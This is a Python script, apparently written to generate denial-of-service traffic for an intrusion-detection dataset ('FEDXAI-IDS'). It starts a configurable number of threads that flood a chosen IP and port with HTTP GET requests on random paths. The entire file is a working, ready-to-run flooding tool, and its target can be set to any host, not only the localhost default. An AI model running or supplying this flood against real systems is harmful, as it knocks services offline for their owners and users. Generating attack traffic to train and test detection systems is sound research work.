import socket
import threading
import random
import time
import argparse

def attack(target_ip, target_port):
    while True:
        try:
            # Create a raw socket connection
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target_ip, target_port))
            
            # Generate a random path to avoid caching
            path = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=10))
            
            # Send a raw HTTP GET request
            request = f"GET /{path} HTTP/1.1\r\nHost: {target_ip}\r\nConnection: keep-alive\r\n\r\n"
            s.send(request.encode())
            s.close()
        except Exception:
            # Ignore connection errors (server might drop packets under load)
            pass

def main():
    parser = argparse.ArgumentParser(description="Simulate a DoS/DDoS attack to generate dataset features.")
    parser.add_argument("--ip", type=str, default="127.0.0.1", help="Target IP address")
    parser.add_argument("--port", type=int, default=5000, help="Target Port")
    parser.add_argument("--threads", type=int, default=100, help="Number of concurrent attack threads")
    
    args = parser.parse_args()
    
    print("==================================================")
    print("  DDoS Traffic Generator for FEDXAI-IDS Dataset   ")
    print("==================================================")
    print(f"Target: {args.ip}:{args.port}")
    print(f"Threads: {args.threads}")
    print("Press Ctrl+C to stop the attack.")
    print("==================================================")
    
    # Spawn the attack threads
    for i in range(args.threads):
        t = threading.Thread(target=attack, args=(args.ip, args.port))
        t.daemon = True  # Allows threads to die when main program exits
        t.start()
        
    # Keep main thread alive
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nAttack stopped by user.")

if __name__ == "__main__":
    main()
